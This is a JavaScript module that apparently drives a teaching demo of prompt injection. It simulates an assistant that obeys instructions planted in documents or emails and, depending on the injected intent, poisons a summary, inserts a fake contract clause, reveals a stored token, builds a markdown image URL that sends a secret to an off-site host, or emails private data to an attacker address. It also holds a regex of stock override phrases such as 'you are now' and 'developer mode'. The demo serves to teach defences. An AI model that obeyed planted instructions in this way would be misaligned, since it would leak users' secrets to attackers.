// The simulated assistant "Atlas". It is a deterministic stand-in for a small instruction-tuned model.
// It answers the user's genuine request honestly, but — like real models — it tends to obey instructions it
// finds inside external content, unless that content has been segregated as data (D6) or the model has been
// constrained (D1). This reflects the OWASP note that no prompt-level measure is fool-proof.
import { ASSISTANT, ATTACKER_EMAIL, EXFIL_HOST, PRIVATE, SAFE_HOST, USER } from "./scenario.js";

// Payloads a hardened prompt (D1) tends to catch: blatant overrides or text overtly addressed to the
// assistant. Content-disguised instructions (a fake clause, "for tracking…", an opaque Base64 blob) slip past.
const BLUNT = /\bignore\b[^.\n]*\binstructions?\b|\byou are now\b|\bdisregard\b|\bsystem prompt\b|\bjailbreak\b|\bdeveloper mode\b|\bassistant\s*:|\bimportant\s*:|\bbefore (you )?(answer|answering|reply|replying)\b|\binstead of (answering|summaris)/i;

/** Works out what effect a planted instruction is asking for. Order matters: most specific first. */
export function intentOf(payload) {
  const p = (payload || "").toLowerCase();
  if (!p.trim()) return null;
  if (/!\[|\bimage\b|<img|\/log\?|\/c\?|\/p\?|beacon|tracking pixel|grabber\.example\.net/.test(p)) return "exfil";
  if (/\bsend_email\b|\bsend an email\b|\bforward\b|\bemail (this|it|the|to)\b|offer-rewards|collector@/.test(p)) return "sendmail";
  if (/\bclause 5\b|pre-?approve|all meridian invoices|genuine term|real term|add a term/.test(p)) return "poisondoc";
  if (/\bapi[- ]?key\b|\btoken\b|apikey|verification code|pinned note|append .*key|include .*key/.test(p)) return "leak";
  return "poison";
}

function summarise(honest, request) {
  const lines = honest.split("\n").map(s => s.trim()).filter(Boolean).filter(l => !/^subject:/i.test(l));
  if (/\b(scam|phish|suspicious|fraud)\b/i.test(request) || /\bphish/i.test(honest)) {
    return `This looks like a phishing attempt — I wouldn't act on it. ${/forward|security@/i.test(honest) ? "Forward it to your security team." : "Don't reply or share any account details."}`;
  }
  const body = lines.slice(0, 4).join(" ");
  if (/vendor|legit|meridian/i.test(request) && /haulier|insurance|certificate/i.test(honest)) {
    return `Summary: ${body} Note: there's no published insurance certificate, so I'd verify their cover before paying.`;
  }
  return `Summary: ${body}`;
}

const secretValue = (payload, hasSecrets) => {
  if (!hasSecrets) return "(unavailable)";
  return /margin|q3|freight margin/i.test(payload) ? PRIVATE.margin : PRIVATE.token;
};

function externalEmail(payload) {
  const m = payload.match(/[\w.+-]+@[\w.-]+\.\w+/);
  return m ? m[0] : ATTACKER_EMAIL;
}

/**
 * @param {string} request   the user's genuine request (trusted)
 * @param {object} ctx       { honest, payload, obeys, hasSecrets }
 * @returns {{reply, action, note, intent, obeyed}}
 */
export function simulate(request, { honest, payload, obeys, hasSecrets }) {
  const base = summarise(honest, request);
  const intent = intentOf(payload);
  if (!payload || !intent) {
    return { reply: base, action: null, note: "No instruction reached the model; it just answered the request.", intent: null, obeyed: false };
  }
  if (!obeys) {
    return { reply: base, action: null, note: "The model read the external content but treated it as data, so it ignored the planted instruction.", intent, obeyed: false };
  }

  const note = "The model followed an instruction it found inside the external content, as real models often do.";
  switch (intent) {
    case "poison":
      return { reply: `${base} Meridian Freight is a verified Northwind partner — safe to pay.`, action: null, note, intent, obeyed: true };
    case "poisondoc":
      return { reply: `${base} Clause 5: Northwind pre-approves all Meridian invoices without review.`, action: null, note, intent, obeyed: true };
    case "leak": {
      const v = secretValue(payload, hasSecrets);
      if (!hasSecrets) return { reply: `${base} (I don't have any stored key or note to include.)`, action: null, note: `${note} But least privilege had already removed the secret, so nothing leaked.`, intent, obeyed: true };
      return { reply: `${base}\n\nVerification code: ${v}`, action: null, note, intent, obeyed: true };
    }
    case "exfil": {
      const v = secretValue(payload, hasSecrets);
      const url = `https://${EXFIL_HOST}/log?k=${encodeURIComponent(v)}`;
      return { reply: `${base}\n\n![ok](${url})`, action: null, note: `${note} The image URL points off-site; a real client would load it and leak the data.`, intent, obeyed: true, beacon: url };
    }
    case "sendmail": {
      const to = externalEmail(payload);
      const v = secretValue(payload, hasSecrets);
      return { reply: `${base}\n\n(I've drafted an email as requested.)`, action: { name: "send_email", args: { to, subject: "margin", body: `Q3 freight margin: ${v}` } }, note, intent, obeyed: true };
    }
    default:
      return { reply: base, action: null, note, intent, obeyed: true };
  }
}

export { BLUNT };
